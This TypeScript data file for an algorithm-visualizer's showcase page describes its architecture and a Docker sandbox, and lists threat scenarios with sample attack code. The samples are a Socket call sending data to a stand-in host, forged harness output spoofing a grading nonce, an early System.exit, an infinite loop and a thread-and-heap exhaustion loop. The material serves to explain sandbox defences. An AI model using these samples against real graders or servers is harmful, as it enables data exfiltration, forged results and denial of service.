import type { PublicShowcaseResponse } from '@/types/api';

export type ArchitectureStageId = 'frontend' | 'backend' | 'sandbox' | 'ai';

export interface ArchitectureMetricTie {
  label: string;
  value: string;
}

export interface ArchitectureStageSpec {
  id: ArchitectureStageId;
  stepNumber: string;
  title: string;
  subtitle: string;
  badge: string;
  flow: readonly string[];
  guarantees: readonly string[];
  metricTies: readonly ArchitectureMetricTie[];
  boundaries: readonly string[];
}

export type ThreatScenarioId =
  'system-exit' | 'network-exfil' | 'verdict-forge' | 'infinite-loop' | 'fork-bomb';

export interface SandboxThreatScenario {
  id: ThreatScenarioId;
  label: string;
  attackVector: string;
  verdict: 'TIMEOUT' | 'SECURITY_VIOLATION' | 'RUNTIME_ERROR';
  badgeVariant: 'warning' | 'destructive';
  code: string;
  defenseFlags: readonly string[];
  explanation: string;
}

export function buildArchitectureStages(
  showcase: PublicShowcaseResponse,
): readonly ArchitectureStageSpec[] {
  return [
    {
      id: 'frontend',
      stepNumber: '01',
      title: 'React 19 Route-Split SPA',
      subtitle:
        '345.65 kB entry + lazy chunks, 7 visualizer renderers, Monaco Java 21 Editor, responsive mobile drawer',
      badge: 'Client Runtime',
      flow: [
        'Public routes load a 345.65 kB entry bundle and lazily hydrate authenticated workspace pages inside React Suspense.',
        'useTracePlayer drives synchronized TraceEvent playback across 7 visualizer renderers paired line-by-line with Java 21 source.',
        'Monaco Java 21 Editor streams Sandbox and Challenge runs via SSE/polling while the responsive mobile drawer preserves navigation down to 390 px.',
      ],
      guarantees: [
        'Route-level lazy splitting avoids shipping Monaco Editor or Admin/Instructor bundles on initial public visits.',
        'Auth-aware navigation and RouteGuards preserve deep-link destinations across sign-in redirects.',
        'Supports Light and Dark Compiler-Trace Blueprint themes and honors prefers-reduced-motion.',
      ],
      metricTies: [
        { label: 'Live Visualizers', value: String(showcase.liveTraceCount) },
        { label: 'Renderers', value: '7 Paradigms' },
        { label: 'Entry Bundle', value: '345.65 kB' },
      ],
      boundaries: [
        'frontend/src/features/public/ — PublicNavbar, LandingPage, PublicTracePlayground, AboutPage',
        'frontend/src/features/visualizer/ — 7 renderers (Array, String, DP, Backtracking, Tree, Graph, LinkedList)',
        'frontend/src/features/sandbox/ — Monaco Java 21 Editor + execution stream console',
      ],
    },
    {
      id: 'backend',
      stepNumber: '02',
      title: 'Spring Boot 3 Modular API',
      subtitle: `Flyway V1+V2, JWT RBAC/IDOR guards, ${showcase.liveTraceCount} deterministic TraceGenerators, ${showcase.totalAlgorithms} catalog entries`,
      badge: 'Core API',
      flow: [
        'Spring Security validates JWT bearer tokens, enforces STUDENT / INSTRUCTOR / ADMIN RBAC, and blocks cross-user IDOR access.',
        `Flyway V1+V2 migrations seed ${showcase.totalAlgorithms} algorithms across ${showcase.categoryCount} categories, ${showcase.courseCount} courses, ${showcase.lessonCount} lessons, and ${showcase.challengeCount} challenges.`,
        `AlgorithmModuleService invokes ${showcase.liveTraceCount} deterministic TraceGenerators to return step-level snapshots without spawning containers.`,
      ],
      guarantees: [
        'Public endpoints (/api/v1/public/showcase and /api/v1/public/trace-preview) expose zero PII, emails, audit logs, or hidden test cases.',
        'POST /api/v1/public/trace-preview restricts unauthenticated previews to a strict 4-slug allowlist.',
        'OpenApiContractParityTest verifies DTO and endpoint parity with docs/API_SPECIFICATION.yaml.',
      ],
      metricTies: [
        { label: 'Catalog Entries', value: String(showcase.totalAlgorithms) },
        { label: 'TraceGenerators', value: String(showcase.liveTraceCount) },
        { label: 'Categories', value: String(showcase.categoryCount) },
      ],
      boundaries: [
        'backend/.../security/ — JWT auth filter, RBAC role checks, IDOR ownership enforcement',
        'backend/.../algorithm/ — Deterministic TraceGenerators + 14-category curriculum catalog',
        'backend/.../db/migration/ — Flyway V1+V2 relational schema & seed data',
      ],
    },
    {
      id: 'sandbox',
      stepNumber: '03',
      title: 'Hardened Docker Java 21 Sandbox',
      subtitle:
        'sandbox-worker, --network=none, --read-only, seccomp-jvm21.json, TrustedChallengeEvaluator',
      badge: 'Isolation Boundary',
      flow: [
        'API dispatches code execution jobs over Redis so untrusted student Java 21 code never runs inside the Spring Boot JVM.',
        'sandbox-worker launches a disposable non-root algoviz-sbx-* container with --network=none, --read-only, --cap-drop=ALL, and seccomp-jvm21.json.',
        'TrustedChallengeEvaluator validates the per-run 256-bit SecureRandom nonce (__AV_END__:<nonce>) before grading test verdicts.',
      ],
      guarantees: [
        'Zero network egress (--network=none) and dropped Linux capabilities (--cap-drop=ALL) block exfiltration and privilege escalation.',
        'Cgroup resource caps (--memory=256m, --pids-limit=64, RUN_TIMEOUT_MS=3000) defeat fork bombs and infinite loops.',
        'Hidden challenge test inputs and expected outputs never leave the trusted backend/worker boundary.',
      ],
      metricTies: [
        { label: 'Guarded Challenges', value: String(showcase.challengeCount) },
        { label: 'Time / Memory Cap', value: '3000 ms / 256 MB' },
        { label: 'PID Ceiling', value: '64 Processes' },
      ],
      boundaries: [
        'sandbox-worker/.../DockerCommandBuilder.java — Hardened container flags & limits clamping',
        'sandbox-worker/.../TrustedChallengeEvaluator.java — Nonce verification & SIGSYS grading',
        'sandbox-worker/docker/seccomp-jvm21.json — Tightened JVM 21 syscall filter',
      ],
    },
    {
      id: 'ai',
      stepNumber: '04',
      title: `Gemini + ${showcase.ragDocumentCount}-Doc RAG & Redis Cache`,
      subtitle:
        'prompt-injection sanitization, non-spoiler HINT redaction, Redis ai:cache:*, FallbackAiTutorProvider',
      badge: 'AI Governance',
      flow: [
        'Incoming tutor queries undergo prompt-injection sanitization, length bounding, and non-spoiler HINT-mode redaction rules.',
        `The RAG retriever grounds context across ${showcase.ragDocumentCount} DSA documents and checks Redis ai:cache:* before calling Gemini.`,
        'If Gemini is unavailable, disabled, or rate-limited, FallbackAiTutorProvider delivers deterministic Socratic guidance seamlessly.',
      ],
      guarantees: [
        'Redis ai:cache:* hits return cached explanations immediately without decrementing the learner daily quota.',
        'HINT mode strips full solution code blocks so challenge learners receive Socratic nudges instead of spoilers.',
        'Admin Console dynamically governs daily user/global quotas and logs changes to the audit trail.',
      ],
      metricTies: [
        { label: 'RAG Documents', value: String(showcase.ragDocumentCount) },
        { label: 'Cache Keyspace', value: 'ai:cache:*' },
        { label: 'Fallback Engine', value: 'FallbackAiTutorProvider' },
      ],
      boundaries: [
        'backend/.../ai/ — Prompt-injection sanitizer, HINT redaction, RAG document corpus',
        'backend/.../ai/cache/ — Redis ai:cache:* response caching & quota tracking',
        'backend/.../ai/provider/ — Gemini client + FallbackAiTutorProvider',
      ],
    },
  ];
}

export const SANDBOX_THREAT_SCENARIOS: readonly SandboxThreatScenario[] = [
  {
    id: 'system-exit',
    label: 'System.exit(0) Termination',
    attackVector: 'Premature JVM Shutdown',
    verdict: 'SECURITY_VIOLATION',
    badgeVariant: 'destructive',
    code: `public class Solution {
    public int[] twoSum(int[] nums, int target) {
        System.exit(0); // Attempt to abort runner early with exit code 0
        return new int[]{0, 1};
    }
}`,
    defenseFlags: [
      '_AlgoVizRunner nonce',
      '__AV_END__:<nonce>',
      'TrustedChallengeEvaluator',
      '--cap-drop=ALL',
    ],
    explanation:
      'Terminating early prevents _AlgoVizRunner from executing all test cases and emitting the signed __AV_END__:<nonce> footer. TrustedChallengeEvaluator rejects incomplete runs with SECURITY_VIOLATION.',
  },
  {
    id: 'network-exfil',
    label: 'Outbound Socket Exfiltration',
    attackVector: 'Hidden Test Data Exfiltration',
    verdict: 'SECURITY_VIOLATION',
    badgeVariant: 'destructive',
    code: `import java.net.Socket;

public class Solution {
    public int[] twoSum(int[] nums, int target) throws Exception {
        try (Socket sock = new Socket("collect.example.invalid", 443)) {
            sock.getOutputStream().write(target);
        }
        return new int[]{0, 1};
    }
}`,
    defenseFlags: [
      '--network=none',
      '--cap-drop=ALL',
      '--security-opt=no-new-privileges:true',
      'seccomp-jvm21.json',
    ],
    explanation:
      'Containers launch with --network=none and --cap-drop=ALL, eliminating external network interfaces and raw capabilities. Blocked syscalls under seccomp-jvm21.json terminate with exit 159 (SIGSYS) and grade SECURITY_VIOLATION.',
  },
  {
    id: 'verdict-forge',
    label: 'Stdout Verdict Forge / Nonce Spoof',
    attackVector: 'Harness Channel Spoofing',
    verdict: 'SECURITY_VIOLATION',
    badgeVariant: 'destructive',
    code: `public class Solution {
    public int[] twoSum(int[] nums, int target) {
        System.out.println("__AV_CASE__:fake-nonce:1:OK:e30=");
        System.out.println("__AV_END__:fake-nonce");
        return new int[]{};
    }
}`,
    defenseFlags: [
      '_AlgoVizRunner nonce',
      'MessageDigest.isEqual()',
      'TrustedChallengeEvaluator',
      '--read-only',
    ],
    explanation:
      'Every run generates a fresh 256-bit SecureRandom nonce unknown to untrusted code while _AlgoVizRunner isolates System.out during grading. TrustedChallengeEvaluator validates nonces in constant time via MessageDigest.isEqual(), rejecting forged output as SECURITY_VIOLATION.',
  },
  {
    id: 'infinite-loop',
    label: 'Infinite Loop O(∞)',
    attackVector: 'CPU Starvation / Worker Hang',
    verdict: 'TIMEOUT',
    badgeVariant: 'warning',
    code: `public class Solution {
    public int[] twoSum(int[] nums, int target) {
        while (true) {
            // Unbounded busy loop attempting to exhaust worker threads
        }
    }
}`,
    defenseFlags: ['RUN_TIMEOUT_MS=3000', '--cpus=0.5', 'docker rm -f algoviz-sbx-*'],
    explanation:
      'ContainerRunner enforces RUN_TIMEOUT_MS=3000 (clamped between 500 ms and 10000 ms) alongside CPU throttling. On deadline expiry, the container is forcibly removed and TrustedChallengeEvaluator reports TIMEOUT.',
  },
  {
    id: 'fork-bomb',
    label: 'Fork Bomb / Memory Exhaustion',
    attackVector: 'PID & Heap Exhaustion',
    verdict: 'RUNTIME_ERROR',
    badgeVariant: 'warning',
    code: `public class Solution {
    public int[] twoSum(int[] nums, int target) {
        byte[] heapSpike = new byte[512 * 1024 * 1024]; // Exceeds 256 MB cap
        while (true) {
            new Thread(() -> {}).start(); // Blocked by 64 PID ceiling
        }
    }
}`,
    defenseFlags: [
      '--pids-limit=64',
      '--memory=256m',
      '--memory-swap=256m',
      '--read-only',
      'seccomp-jvm21.json',
    ],
    explanation:
      'Hard cgroup caps bound processes/threads with --pids-limit=64 and lock memory+swap to --memory=256m on a --read-only root filesystem. Heap exhaustion surfaces as OutOfMemoryError (RUNTIME_ERROR) while blocked clone/fork syscalls trigger SIGSYS (SECURITY_VIOLATION).',
  },
];
